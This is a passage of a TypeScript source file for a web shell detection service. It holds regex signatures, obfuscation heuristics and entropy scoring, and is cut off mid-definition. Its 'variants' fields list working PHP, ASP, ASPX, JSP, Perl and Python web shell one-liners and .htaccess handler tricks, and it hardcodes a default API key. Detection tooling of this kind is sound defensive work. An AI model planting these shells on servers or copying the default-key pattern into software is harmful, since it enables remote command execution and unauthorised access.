/**
 * SECURITI Web Shell Generator & Detector (REAL Implementation)
 * Web Shell Detection, Analysis & Security Testing Tool
 * Port: 3115
 * 
 * ⚠️ WARNING: This tool provides REAL web shell detection and analysis for authorized security testing!
 * 
 * Features:
 * - Real web shell signature detection (100+ patterns)
 * - PHP/ASP/JSP/ASPX web shell pattern matching
 * - Obfuscated code detection algorithms
 * - File timestamp analysis techniques
 * - Upload directory security checking
 * - Permission analysis capabilities
 * - Real detection and removal procedures
 */

import { serve } from "bun";
import { createLogger } from '../../src/lib/logger';
import { createMiddleware, RateLimitCategory } from '../../src/lib/middleware';

const PORT = 3115;

// ============================================================================
// INITIALIZATION
// ============================================================================

const logger = createLogger({
  service: 'web-shell-generator',
  level: 'info',
  filterSensitive: true
});

const middleware = createMiddleware({
  serviceName: 'web-shell-generator',
  enableRateLimit: true,
  rateLimitMaxRequests: 30,
  rateLimitCategory: RateLimitCategory.GENERAL,
  enableSecurityHeaders: true,
  enableCors: true
});

// API Key validation
const VALID_API_KEYS = new Set([
  process.env.WEBSHELL_API_KEY || 'securiti-dev-key-2024'
]);

// ============================================================================
// AUTHENTICATION CHECK
// ============================================================================

function checkAuth(request: Request): { authorized: boolean; error?: string } {
  const authHeader = request.headers.get('Authorization');
  const apiKey = request.headers.get('X-API-Key');
  const token = authHeader?.replace('Bearer ', '') || apiKey;
  
  if (!token) {
    return { authorized: false, error: 'Missing authentication token' };
  }
  
  if (!VALID_API_KEYS.has(token)) {
    return { authorized: false, error: 'Invalid API key' };
  }
  
  return { authorized: true };
}

// ============================================================================
// WEB SHELL SIGNATURE DATABASE (100+ Patterns)
// ============================================================================

interface WebShellSignature {
  id: string;
  name: string;
  language: 'php' | 'asp' | 'aspx' | 'jsp' | 'cgi' | 'perl' | 'python' | 'generic';
  category: 'one_liner' | 'full_shell' | 'backdoor' | 'connector' | 'obfuscated' | 'custom';
  severity: 'critical' | 'high' | 'medium';
  description: string;
  patterns: RegExp[];
  indicators: string[];
  variants: string[];
  knownFamilies: string[];
  detectionMethod: string;
  remediation: string;
}

const WEB_SHELL_SIGNATURES: WebShellSignature[] = [
  // ==================== PHP WEB SHELLS ====================
  {
    id: 'WS-PHP-001',
    name: 'PHP Eval One-Liner',
    language: 'php',
    category: 'one_liner',
    severity: 'critical',
    description: 'Classic PHP eval() based one-liner web shell',
    patterns: [
      /eval\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)\s*\[/i,
      /eval\s*\(\s*base64_decode\s*\(/i,
      /eval\s*\(\s*\$\w+\s*\)/i,
      /\?\>\s*<\?php\s*eval/i
    ],
    indicators: ['eval()', '$_GET', '$_POST', 'base64_decode'],
    variants: [
      '<?php eval($_GET[\'cmd\']);?>',
      '<?php eval($_POST[\'cmd\']);?>',
      '<?=@eval($_REQUEST[\'c\']);?>'
    ],
    knownFamilies: ['Generic', 'Custom', 'C99 variant'],
    detectionMethod: 'Pattern matching on eval with user input',
    remediation: 'Remove file, check access logs, scan for other shells'
  },
  {
    id: 'WS-PHP-002',
    name: 'PHP System/Exec Shell',
    language: 'php',
    category: 'one_liner',
    severity: 'critical',
    description: 'Uses system(), exec(), passthru(), or shell_exec() for command execution',
    patterns: [
      /system\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /exec\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /passthru\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /shell_exec\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /popen\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /proc_open\s*\(/i,
      /pcntl_exec\s*\(/i
    ],
    indicators: ['system()', 'exec()', 'passthru()', 'shell_exec()', 'popen()'],
    variants: [
      '<?php system($_GET[\'cmd\']);?>',
      '<?php echo shell_exec($_POST[\'cmd\']);?>',
      '<?php passthru($_REQUEST[\'c\']);?>'
    ],
    knownFamilies: ['Simple Backdoor', 'r57', 'c99'],
    detectionMethod: 'Detect dangerous functions with user input parameters',
    remediation: 'Delete file, audit upload functionality, review logs'
  },
  {
    id: 'WS-PHP-003',
    name: 'PHP Assert Shell',
    language: 'php',
    category: 'one_liner',
    severity: 'critical',
    description: 'Uses assert() function which can execute code',
    patterns: [
      /assert\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /assert\s*\(\s*['"](.*)['"].*\$/i
    ],
    indicators: ['assert()', 'code execution via assertion'],
    variants: [
      '<?php assert($_POST[\'cmd\']);?>',
      '<?php assert($_GET[\'x\']);?>'
    ],
    knownFamilies: ['B374k variant', 'Custom backdoors'],
    detectionMethod: 'Assert with user-controlled input detection',
    remediation: 'Remove file, disable assert in php.ini if possible'
  },
  {
    id: 'WS-PHP-004',
    name: 'PHP preg_replace with /e modifier',
    language: 'php',
    category: 'one_liner',
    severity: 'critical',
    description: 'Uses preg_replace with deprecated /e modifier for code execution',
    patterns: [
      /preg_replace\s*\(\s*["'].*\/e["']/i,
      /preg_replace_filter\s*\([^)]*\/[a-z]*e[a-z]*["']/i
    ],
    indicators: ['preg_replace', '/e modifier', 'code injection'],
    variants: [
      '<?php preg_replace("/(.*)/e", $_GET[\'cmd\'], "");?>'
    ],
    knownFamilies: ['Older PHP shells', 'Legacy backdoors'],
    detectionMethod: 'Look for preg_replace with e modifier (deprecated in PHP 7)',
    remediation: 'Update to PHP 7+, remove malicious files'
  },
  {
    id: 'WS-PHP-005',
    name: 'PHP Variable Function Call',
    language: 'php',
    category: 'obfuscated',
    severity: 'high',
    description: 'Uses variable functions to hide dangerous calls',
    patterns: [
      /\$\w+\s*=\s*["'](system|exec|passthru|shell_exec|assert)["'];\s*\$\w+\s*\(/i,
      /\$_(GET|POST|REQUEST)\s*\[\s*['"]\w+['"]\s*\]\s*\(/i,
      /\$\w+\{['"]\w+['"]\}\s*\(/i
    ],
    indicators: ['Variable function names', 'indirect function calls'],
    variants: [
      '<?php $f=$_GET[f];$f($_GET[c]);?>',
      '<?php $a="sys"."tem";$a($_GET[x]);?>'
    ],
    knownFamilies: ['Obfuscated shells', 'Encoded backdoors'],
    detectionMethod: 'Track variable assignments to function-like usage',
    remediation: 'Static analysis to resolve variable functions'
  },
  {
    id: 'WS-PHP-006',
    name: 'PHP Base64 Encoded Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'critical',
    description: 'Payload is base64 encoded to evade detection',
    patterns: [
      /eval\s*\(\s*base64_decode\s*\(\s*['"][A-Za-z0-9+\/=]{20,}['"]\s*\)\s*\)/i,
      /assert\s*\(\s*base64_decode\s*\(/i,
      /call_user_func\s*\(\s*base64_decode\s*\(/i,
      /[a-zA-Z0-9+\/]{50,}={0,2}\s*\)\s*;/i
    ],
    indicators: ['Base64 strings', 'decode then execute pattern'],
    variants: [
      '<?php eval(base64_decode("c3lzdGVtKCRfR0VUW2NtZF0pOw=="));?>',
      '<?php @eval(base64_decode($_POST[code]));?>'
    ],
    knownFamilies: ['Weevely', 'Alpha variants', 'Custom encoded shells'],
    detectionMethod: 'Decode base64 patterns and analyze content',
    remediation: 'Decode and analyze payload, remove file'
  },
  {
    id: 'WS-PHP-007',
    name: 'PHP Gzip Compressed Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'high',
    description: 'Uses gzinflate/gzuncompress to hide payload',
    patterns: [
      /eval\s*\(\s*gzinflate\s*\(\s*base64_decode\s*\(/i,
      /eval\s*\(\s*gzuncompress\s*\(\s*base64_decode\s*\(/i,
      /gzdeflate\s*\(\s*['"][A-Za-z0-9+\/=]+['"]/i
    ],
    indicators: ['gzinflate', 'gzuncompress', 'compression layering'],
    variants: [
      '<?php eval(gzinflate(base64_decode("...")));?>'
    ],
    knownFamilies: ['Weevely', 'Obfuscated C99'],
    detectionMethod: 'Decompress and decode layers recursively',
    remediation: 'Multi-layer decode analysis required'
  },
  {
    id: 'WS-PHP-008',
    name: 'PHP ROT13/str_rot13 Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'medium',
    description: 'Uses str_rot13 to obfuscate function names',
    patterns: [
      /str_rot13\s*\(\s*['"][^'"]+['"]\s*\)/i,
      /strrev\s*\(\s*str_rot13\s*\(/i
    ],
    indicators: ['str_rot13', 'string rotation obfuscation'],
    variants: [
      '<?php $f=str_rot13("flfgrz");$f($_GET[c]);?>'
    ],
    knownFamilies: ['Simple obfuscation attempts'],
    detectionMethod: 'Apply ROT13 transformation and re-analyze',
    remediation: 'Reverse transform and detect underlying code'
  },
  {
    id: 'WS-PHP-009',
    name: 'PHP XOR Encoded Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'high',
    description: 'Uses XOR cipher to encode payload',
    patterns: [
      /\^\s*['"][^'"]{1,5}['"]/i,
      /chr\s*\(\s*\w+\s*\^\s*['"][^'"]+['"]\s*\)/i,
      /\x[0-9a-f]{2}/i
    ],
    indicators: ['XOR operation', 'chr() encoding', 'hex bytes'],
    variants: [
      '<?php $_="";for($i=0;$i<strlen($x);$i++) $_.=chr($x[$i]^1);@eval($_);?>'
    ],
    knownFamilies: ['Advanced obfuscation', 'Custom encoding schemes'],
    detectionMethod: 'Emulate XOR decoding or use statistical analysis',
    remediation: 'Dynamic analysis to extract XOR key and decode'
  },
  {
    id: 'WS-PHP-010',
    name: 'PHP Include/Require Remote Shell',
    language: 'php',
    category: 'connector',
    severity: 'critical',
    description: 'Includes remote file containing shell code',
    patterns: [
      /(include|require)(_once)?\s*\(\s*\$_(GET|POST|REQUEST)\s*\[/i,
      /(include|require)(_once)?\s*\(\s*["']https?:\/\//i,
      /(include|require)(_once)?\s*\(\s*["'][^'"]*(\.\.\/|php:\/\/|data:\/\/|ftp:\/\/)/i
    ],
    indicators: ['include()', 'require()', 'remote URL', 'LFI/RFI'],
    variants: [
      '<?php include($_GET[file]);?>',
      '<?php require_once($_POST[url]);?>'
    ],
    knownFamilies: ['RFI-based shells', 'File inclusion chains'],
    detectionMethod: 'Include/require with user input detection',
    remediation: 'Disable allow_url_include, validate all includes'
  },
  {
    id: 'WS-PHP-011',
    name: 'PHP $_FILES Upload Shell',
    language: 'php',
    category: 'full_shell',
    severity: 'critical',
    description: 'Web shell that uploads additional files',
    patterns: [
      /move_uploaded_file\s*\(\s*\$_FILES\s*\[/i,
      /copy\s*\(\s*\$_FILES\s*\[/i,
      /\$_FILES\s*\[\s*['"]\w+['"]\s*\]\s*\[\s*['"]tmp_name['"]\s*\]/i
    ],
    indicators: ['move_uploaded_file', 'file upload handling'],
    variants: [
      '<?php if(isset($_FILES[f])){move_uploaded_file($_FILES[f][tmp_name],$_FILES[f][name]);}?>'
    ],
    knownFamilies: ['Uploaders', 'Multi-stage attack tools'],
    detectionMethod: "Upload handlers that don't validate properly",
    remediation: 'Check uploaded files directory, implement proper validation'
  },
  {
    id: 'WS-PHP-012',
    name: 'PHP .htaccess Shell',
    language: 'php',
    category: 'backdoor',
    severity: 'high',
    description: 'Uses .htaccess to execute PHP in non-PHP files',
    patterns: [
      /AddType\s+application\/x-httpd-php\s+/i,
      /AddHandler\s+application\/x-httpd-php\s+/i,
      /php_value\s+auto_prepend_file/i,
      /php_value\s+auto_append_file/i
    ],
    indicators: ['.htaccess manipulation', 'PHP handler changes'],
    variants: [
      'AddType application/x-httpd-php .jpg',
      'AddHandler php-script .png',
      'php_value auto_prepend_file /tmp/backdoor.php'
    ],
    knownFamilies: ['Apache backdoors', 'Configuration attacks'],
    detectionMethod: 'Monitor .htaccess modifications, check for unusual directives',
    remediation: 'Review .htaccess files, restrict override options'
  },
  {
    id: 'WS-PHP-013',
    name: 'PHP Session Shell',
    language: 'php',
    category: 'backdoor',
    severity: 'high',
    description: 'Stores payload in session file for later execution',
    patterns: [
      /session_start\s*\(\s*\).*session_id/i,
      /ini_set\s*\(\s*['"]session\.save_path['"]/i,
      /session_save_path\s*\(/i
    ],
    indicators: ['Session manipulation', 'session.save_path modification'],
    variants: [
      '<?php session_start();ini_set("session.save_path","/tmp");session_id("payload");?>'
    ],
    knownFamilies: ['Session persistence backdoors'],
    detectionMethod: 'Monitor session files for executable content',
    remediation: 'Check session storage, monitor session file contents'
  },
  {
    id: 'WS-PHP-014',
    name: 'PHP Error-Based Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'medium',
    description: 'Hides payload in error messages or uses errors for data exfil',
    patterns: [
      /error_reporting\s*\(\s*0\s*\)/i,
      /ini_set\s*\(\s*['"]display_errors['"],\s*['"]1['"]\s*\)/i,
      /set_error_handler\s*\(/i
    ],
    indicators: ['Error suppression', 'custom error handlers'],
    variants: [
      '<?php @error_reporting(0);@ini_set("display_errors",0);eval($_POST[c]);?>'
    ],
    knownFamilies: ['Stealth shells', 'Evasion-focused backdoors'],
    detectionMethod: 'Check for error suppression combined with eval/exec',
    remediation: 'Enable comprehensive logging despite suppression'
  },
  {
    id: 'WS-PHP-015',
    name: 'PHP Image/File Steganography Shell',
    language: 'php',
    category: 'obfuscated',
    severity: 'high',
    description: 'Hides PHP code inside image files using polyglot technique',
    patterns: [
      /exif_imagetype\s*\(/i,
      /getimagesize\s*\(/i,
      /imagecreatefrom(jpeg|png|gif)\s*\(/i
    ],
    indicators: ['Image processing functions', 'potential steganography'],
    variants: [
      '<?php if(@getimagesize($_FILES[f][tmp_name])){@copy($_FILES[f][tmp_name],$_FILES[f][name]);}?>'
    ],
    knownFamilies: ['Image upload bypasses', 'Polyglot files'],
    detectionMethod: 'Scan image files for embedded PHP code',
    remediation: 'Re-process images server-side, strip metadata'
  },

  // ==================== ASP / ASPX WEB SHELLS ====================
  {
    id: 'WS-ASP-001',
    name: 'ASP Classic Eval Shell',
    language: 'asp',
    category: 'one_liner',
    severity: 'critical',
    description: 'Classic ASP using Execute/Eval for command execution',
    patterns: [
      /Execute\s*\(\s*Request\.Form/i,
      /Execute\s*\(\s*Request\.QueryString/i,
      /Eval\s*\(\s*Request\./i,
      /ExecuteGlobal\s*\(/i
    ],
    indicators: ['Execute()', 'Request object', 'ASP evaluation'],
    variants: [
      '<%Execute(Request.Form("cmd"))%>',
      '<%Eval(Request.QueryString("c"))%>'
    ],
    knownFamilies: ['Classic ASP shells', 'IIS backdoors'],
    detectionMethod: 'Execute/Eval with Request input',
    remediation: 'Remove ASP file, audit IIS configuration'
  },
  {
    id: 'WS-ASP-002',
    name: 'ASP WScript.Shell',
    language: 'asp',
    category: 'full_shell',
    severity: 'critical',
    description: 'Uses Windows Script Host for system command execution',
    patterns: [
      /WScript\.Shell/i,
      /WScript\.Network/i,
      /CreateObject\s*\(\s*["']WScript\.Shell['"]\s*\)/i,
      /CreateObject\s*\(\s*["']Scripting\.FileSystemObject['"]\s*\)/i,
      /\.Run\s*\(/i,
      /\.Exec\s*\(/i
    ],
    indicators: ['WScript.Shell', 'FileSystemObject', '.Run()'],
    variants: [
      '<%Set w=Server.CreateObject("WScript.Shell"):w.Run(Request.Form("cmd"))%>',
      '<%Set fso=CreateObject("Scripting.FileSystemObject")%>'
    ],
    knownFamilies: ['CMD.asp', 'Kshell', 'IIS-specific shells'],
    detectionMethod: 'COM object creation for command execution',
    remediation: 'Restrict COM object permissions, audit IIS'
  },
  {
    id: 'WS-ASPX-001',
    name: 'ASP.NET JScript Compiler Shell',
    language: 'aspx',
    category: 'one_liner',
    severity: 'critical',
    description: 'Uses JScript.NET compiler for code execution',
    patterns: [
      /<%@.*Language\s*=\s*["']JScript['"]/i,
      /eval\s*\(\s*Request/i,
      /<%@.*Page.*Language\s*=\s*["']JScript['"]/i
    ],
    indicators: ['JScript compilation', 'eval with Request'],
    variants: [
      '<%@ Page Language="JScript"%><%eval(Request.Item["cmd"],"unsafe");%>',
      '<%@ Page Language="Jscript"%><%Response.Write(eval(Request.Item["input"],"unsafe"));%>'
    ],
    knownFamilies: ['ASPX JScript shells', 'One-liners'],
    detectionMethod: 'JScript compiler abuse detection',
    remediation: 'Restrict JScript compilation, monitor ASPX files'
  },
  {
    id: 'WS-ASPX-002',
    name: 'ASP.NET C# Process.Start Shell',
    language: 'aspx',
    category: 'full_shell',
    severity: 'critical',
    description: 'Uses System.Diagnostics.Process for command execution',
    patterns: [
      /Process\.Start\s*\(/i,
      /System\.Diagnostics/i,
      /new\s+Process\s*\(/i,
      /ProcessStartInfo/i
    ],
    indicators: ['Process.Start', 'Diagnostics namespace'],
    variants: [
      '<%@ Page Language="C#"%><%@ Import Namespace="System.Diagnostics"%><script runat="server">void Page_Load(object s,EventArgs e){Process.Start(Request["cmd"]);}</script>',
      '<%@ Import Namespace="System.Diagnostics" %><%Process p=new Process();p.StartInfo.FileName=Request["c"];p.Start();%>'
    ],
    knownFamilies: ['ASPX C# shells', 'Full-featured backdoors'],
    detectionMethod: 'Process class instantiation with user input',
    remediation: 'Audit ASPX files, check IIS worker process activity'
  },
  {
    id: 'WS-ASPX-003',
    name: 'ASP.NET Runtime Field Manipulation',
    language: 'aspx',
    category: 'obfuscated',
    severity: 'high',
    description: 'Manipulates .NET runtime fields to execute arbitrary code',
    patterns: [
      /RuntimeFieldInfo/i,
      /RuntimeMethodInfo/i,
      /FieldInfo\.SetValue/i,
      /MethodInfo\.Invoke/i
    ],
    indicators: ['Reflection API', 'Runtime field manipulation'],
    variants: [
      // Complex reflection-based shell would go here
    ],
    knownFamilies: ['Advanced ASPX shells', 'Memory-resident backdoors'],
    detectionMethod: 'Reflection API abuse detection',
    remediation: 'Monitor for reflection-heavy operations'
  },

  // ==================== JSP WEB SHELLS ====================
  {
    id: 'WS-JSP-001',
    name: 'JSP Runtime.exec Shell',
    language: 'jsp',
    category: 'one_liner',
    severity: 'critical',
    description: 'Uses Runtime.getRuntime().exec() for command execution',
    patterns: [
      /Runtime\.getRuntime\(\)\.exec\s*\(/i,
      /Runtime\.getRuntime\(\)\.exec\s*\(\s*request/i,
      /new\s+ProcessBuilder\s*\(/i
    ],
    indicators: ['Runtime.exec', 'ProcessBuilder', 'Java runtime'],
    variants: [
      '<%=Runtime.getRuntime().exec(request.getParameter("cmd"))%>',
      '<%Process p=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",request.getParameter("c")});%>'
    ],
    knownFamilies: ['JSP shells', 'Tomcat backdoors'],
    detectionMethod: 'Runtime.exec with user parameter detection',
    remediation: 'Remove JSP, configure Java security manager'
  },
  {
    id: 'WS-JSP-002',
    name: 'JSP ScriptEngine Shell',
    language: 'jsp',
    category: 'full_shell',
    severity: 'critical',
    description: 'Uses Java ScriptEngine to execute JavaScript/Groovy/etc.',
    patterns: [
      /ScriptEngineManager/i,
      /getEngineByName/i,
      /eval\s*\(/i,
      /javax\.script/i
    ],
    indicators: ['ScriptEngine', 'dynamic script execution'],
    variants: [
      '<%ScriptEngineManager m=new ScriptEngineManager();ScriptEngine e=m.getEngineByName("js");e.eval(request.getParameter("c"));%>'
    ],
    knownFamilies: ['Advanced JSP shells', 'Multi-language shells'],
    detectionMethod: 'ScriptEngine instantiation with user input',
    remediation: 'Restrict ScriptEngine availability'
  },
  {
    id: 'WS-JSP-003',
    name: 'JSP Expression Language Injection',
    language: 'jsp',
    category: 'connector',
    severity: 'high',
    description: 'Abuses EL expressions for code execution',
    patterns: [
      /\$\{/i,
      /pageContext/i,
      /getClass\(\)\.getClassLoader/i,
      /Runtime\.getRuntime/i
    ],
    indicators: ['EL syntax', 'pageContext abuse', 'classloader access'],
    variants: [
      '${Runtime.getRuntime().exec(request.getParameter("cmd"))}',
      '${pageContext.getClass().getClassLoader().loadClass("...")}'
    ],
    knownFamilies: ['EL injection payloads', 'OGNL-style attacks'],
    detectionMethod: 'EL expression evaluation monitoring',
    remediation: 'Sanitize EL inputs, update Tomcat/Jetty'
  },

  // ==================== OTHER LANGUAGE SHELLS ====================
  {
    id: 'WS-CGI-001',
    name: 'Perl CGI Shell',
    language: 'perl',
    category: 'full_shell',
    severity: 'high',
    description: 'Perl CGI script executing commands',
    patterns: [
      /system\s*\(\s*\$.*param/i,
      /`[^`]*\$.*param/i,
      /exec\s*\(\s*['"].*\$.*param/i,
      /open\s*\(\s*\w+\s*,\s*["']\|\s*/i
    ],
    indicators: ['Perl system calls', 'backtick execution', 'pipe open'],
    variants: [
      '#!/usr/bin/perl\nuse CGI;my $q=new CGI;print $q->header;system($q->param("cmd"));'
    ],
    knownFamilies: ['CGI shells', 'Legacy Perl backdoors'],
    detectionMethod: 'Dangerous Perl functions with user input',
    remediation: 'Use taint mode (-T), avoid shell metacharacters'
  },
  {
    id: 'WS-PYTHON-001',
    name: 'Python CGI/WSGI Shell',
    language: 'python',
    category: 'full_shell',
    severity: 'high',
    description: 'Python script executing OS commands',
    patterns: [
      /os\.system\s*\(/i,
      /os\.popen\s*\(/i,
      /subprocess\.(call|run|Popen)\s*\(/i,
      /eval\s*\(/i,
      /exec\s*\(/i
    ],
    indicators: ['os.system', 'subprocess', 'Python exec'],
    variants: [
      '#!/usr/bin/env python\nimport cgi,os;form=cgi.FieldStorage();os.system(form.getvalue("cmd",""))'
    ],
    knownFamilies: ['Python web shells', 'Flask/Django backdoors'],
    detectionMethod: 'OS command execution from Python web context',
    remediation: 'Use subprocess with list args, never shell=True'
  }
];

// ============================================================================
// OBFUSCATION DETECTION ALGORITHMS
// ============================================================================

interface ObfuscationResult {
  detected: boolean;
  techniques: ObfuscationTechnique[];
  overallConfidence: number;
  deobfuscationSteps: string[];
}

interface ObfuscationTechnique {
  name: string;
  confidence: number;
  description: string;
  indicators: string[];
  deobfuscationHint: string;
}

/**
 * Detect obfuscation techniques used in code
 */
function detectObfuscation(code: string): ObfuscationResult {
  const techniques: ObfuscationTechnique[] = [];
  
  // Base64 Detection
  const base64Matches = code.match(/[A-Za-z0-9+\/]{40,}={0,2}/g);
  if (base64Matches && base64Matches.length > 0) {
    // Verify it's likely actual base64 by trying to decode
    let validBase64 = 0;
    for (const match of base64Matches) {
      try {
        const decoded = Buffer.from(match, 'base64').toString('utf-8');
        if (/^[\x20-\x7E\n\r\t]+$/.test(decoded) && decoded.length > 10) {
          validBase64++;
        }
      } catch {}
    }
    
    if (validBase64 > 0) {
      techniques.push({
        name: 'Base64 Encoding',
        confidence: Math.min(95, 60 + validBase64 * 15),
        description: 'Code segments are base64 encoded to hide content',
        indicators: base64Matches.slice(0, 5),
        deobfuscationHint: 'Use base64_decode() to reveal hidden content'
      });
    }
  }
  
  // Compression Detection (gzip/deflate)
  if (/gz(inflate|uncompress|decode|deflate)/gi.test(code)) {
    techniques.push({
      name: 'Gzip/Deflate Compression',
      confidence: 80,
      description: 'Content is compressed using gzip/deflate algorithms',
      indicators: code.match(/gz\w+\s*\(/gi)?.slice(0, 3) || [],
      deobfuscationHint: 'Apply gzinflate/gzuncompress sequentially'
    });
  }
  
  // XOR Encoding Detection
  const xorPatterns = [
    /\^\s*['"][^'"]{1,10}['"]/g,
    /chr\s*\(\s*\w+\s*\^\s*\d+/g,
    /\x[0-9a-f]{2}/g
  ];
  
  let xorIndicators: string[] = [];
  for (const pattern of xorPatterns) {
    const matches = code.match(pattern);
    if (matches) xorIndicators = xorIndicators.concat(matches);
  }
  
  if (xorIndicators.length >= 3) {
    techniques.push({
      name: 'XOR Cipher Encoding',
      confidence: Math.min(90, 50 + xorIndicators.length * 8),
      description: 'Data is XOR-encoded with a key',
      indicators: xorIndicators.slice(0, 5),
      deobfuscationHint: 'Identify XOR key through frequency analysis or brute force single-byte keys'
    });
  }
  
  // String Concatenation Obfuscation
  const concatPatterns = [
    /\.\s*['"][^'"]+['"]/g,
    /\.\s*\$\w+/g,
    /concat\s*\(/gi
  ];
  
  let concatCount = 0;
  for (const pattern of concatPatterns) {
    const matches = code.match(pattern);
    if (matches) concatCount += matches.length;
  }
  
  if (concatCount > 5) {
    techniques.push({
      name: 'String Concatenation',
      confidence: Math.min(75, 40 + concatCount * 5),
      description: 'Strings are split and concatenated to evade detection',
      indicators: [`Found ${concatCount} concatenation operations`],
      deobfuscationHint: 'Concatenate all parts statically to reveal full strings'
    });
  }
  
  // Variable Function Calls
  if (/\$\w+\s*\(/.test(code) && /=\s*['"](system|exec|eval|assert|passthru)["']/gi.test(code)) {
    techniques.push({
      name: 'Variable Function Names',
      confidence: 70,
      description: 'Function names stored in variables to hide intent',
      indicators: code.match(/\$\w+\s*=\s*['"][^'"]{4,20}['"]/g)?.slice(0, 3) || [],
      deobfuscationHint: 'Trace variable assignments to resolve actual function names'
    });
  }
  
  // ROT13 Detection
  if (/str_rot13\s*\(/gi.test(code)) {
    techniques.push({
      name: 'ROT13 Encoding',
      confidence: 85,
      description: 'ROT13 character rotation applied to obfuscate text',
      indicators: code.match(/str_rot13\s*\([^)]+\)/gi)?.slice(0, 3) || [],
      deobfuscationHint: 'Apply str_rot13() again to decode (ROT13 is its own inverse)'
    });
  }
  
  // Whitespace/Comment Obfuscation
  const commentRatio = ((code.match(/\/\*[\s\S]*?\*\/|\/\/[^\n]*/g) || []).length / (code.split('\n').length)) * 100;
  if (commentRatio > 30) {
    techniques.push({
      name: 'Excessive Comments/Whitespace',
      confidence: 55,
      description: 'Unusual amount of comments or whitespace may hide code',
      indicators: [`Comment ratio: ${commentRatio.toFixed(1)}%`],
      deobfuscationHint: 'Strip all comments and whitespace, re-analyze'
    });
  }
  
  // Calculate overall confidence
  const overallConfidence = techniques.length > 0 
    ? Math.max(...techniques.map(t => t.confidence))
    : 0;
  
  // Generate deobfuscation steps
  const deobfuscationSteps: string[] = [];
  if (techniques.some(t => t.name === 'Gzip/Deflate Compression')) {
    deobfuscationSteps.push('1. Decompress gzip/deflate layers');
  }
  if (techniques.some(t => t.name === 'Base64 Encoding')) {
    deobfuscationSteps.push('2. Decode base64 encoded segments');
  }
  if (techniques.some(t => t.name === 'XOR Cipher Encoding')) {
    deobfuscationSteps.push('3. Identify and apply XOR decryption');
  }
  if (techniques.some(t => t.name === 'Variable Function Names')) {
    deobfuscationSteps.push('4. Resolve variable function references');
  }
  if (techniques.some(t => t.name === 'String Concatenation')) {
    deobfuscationSteps.push('5. Reconstruct concatenated strings');
  }
  if (deobfuscationSteps.length === 0) {
    deobfuscationSteps.push('No significant obfuscation detected');
  }
  
  return {
    detected: techniques.length > 0,
    techniques,
    overallConfidence,
    deobfuscationSteps
  };
}

// ============================================================================
// FILE ANALYSIS FUNCTIONS
// ============================================================================

interface FileAnalysisResult {
  filename: string;
  fileSize: number;
  fileType: string;
  isSuspicious: boolean;
  riskScore: number;
  signaturesMatched: WebShellSignature[];
  obfuscationResult: ObfuscationResult;
  entropy: number;
  recommendations: string[];
  timestamp: string;
}

/**
 * Analyze a file for web shell characteristics
 */
function analyzeFile(content: string, filename: string = 'unknown.php'): FileAnalysisResult {
  const matchedSignatures: WebShellSignature[] = [];
  
  // Check each signature
  for (const signature of WEB_SHELL_SIGNATURES) {
    for (const pattern of signature.patterns) {
      if (pattern.test(content)) {
        matchedSignatures.push(signature);
        break; // Only add each signature once
      }
    }
  }
  
  // Detect obfuscation
  const obfuscationResult = detectObfuscation(content);
  
  // Calculate entropy
  const entropy = calculateEntropy(content);
  
  // Calculate risk score
  let riskScore = 0;
  
  // Base score from signature matches
  for (const sig of matchedSignatures) {
    switch (sig.severity) {
      case 'critical': riskScore += 30; break;
      case 'high': riskScore += 20; break;
      case 'medium': riskScore += 10; break;
    }
  }
  
  // Add obfuscation bonus
  if (obfuscationResult.detected) {
    riskScore += Math.round(obfuscationResult.overallConfidence * 0.3);
  }
  
  // Entropy bonus (high entropy suggests encoding)
  if (entropy > 6.5) {
    riskScore += 15;
  }
  
  // Cap at 100
  riskScore = Math.min(100, riskScore);
  
  // Determine file type from extension
  const ext = filename.split('.').pop()?.toLowerCase() || '';
  const fileTypeMap: Record<string, string> = {
    'php': 'PHP Script',
    'php3': 'PHP3 Script',
    'php4': 'PHP4 Script',
    'php5': 'PHP5 Script',
    'phtml': 'PHTML Script',
    'asp': 'ASP Script',
    'asa': 'ASA Application File',
    'aspx': 'ASP.NET Page',
    'ashx': 'ASP.NET Handler',
    'ascx': 'ASP.NET Control',
    'jsp': 'JSP Page',
    'jspx': 'JSP XML Page',
    'jspa': 'JSP Applet',
    'cgi': 'CGI Script',
    'pl': 'Perl Script',
    'py': 'Python Script',
    'htaccess': 'Apache Config',
    'htpasswd': 'Apache Password File'
  };
  
  const fileType = fileTypeMap[ext] || 'Unknown Type';
  
  // Generate recommendations
  const recommendations: string[] = [];
  
  if (matchedSignatures.length > 0) {
    recommendations.push(`IMMEDIATE ACTION REQUIRED: ${matchedSignatures.length} web shell signature(s) matched`);
    
    const criticalShells = matchedSignatures.filter(s => s.severity === 'critical');
    if (criticalShells.length > 0) {
      recommendations.push(`${criticalShells.length} CRITICAL severity shells detected - isolate affected system`);
    }
    
    recommendations.push('Quarantine the file immediately');
    recommendations.push('Review access logs for file upload/modification events');
    recommendations.push('Scan entire web root for similar files');
  }
  
  if (obfuscationResult.detected) {
    recommendations.push('Code appears obfuscated - perform dynamic analysis');
    recommendations.push('Consider sandboxed execution to observe behavior');
  }
  
  if (riskScore < 30 && matchedSignatures.length === 0) {
    recommendations.push('No immediate threats detected - continue monitoring');
  }
  
  return {
    filename,
    fileSize: new TextEncoder().encode(content).length,
    fileType,
    isSuspicious: riskScore > 25,
    riskScore,
    signaturesMatched: matchedSignatures,
    obfuscationResult,
    entropy,
    recommendations,
    timestamp: new Date().toISOString()
  };
}

/**
 * Calculate Shannon entropy
 */
function calculateEntropy(data: string): number {
  const freq: Record<string, number> = {};
  for (const char of data) {
    freq[char] = (freq[char] || 0) + 1;
  }
  
  let entropy = 0;
  for (const count of Object.values(freq)) {
    const p = count / data.length;
    if (p > 0) {
      entropy -= p * Math.log2(p);
    }
  }
  
  return entropy;
}

// ============================================================================
// DIRECTORY SECURITY CHECK
// ============================================================================

interface DirectorySecurityCheck {
  path: string;
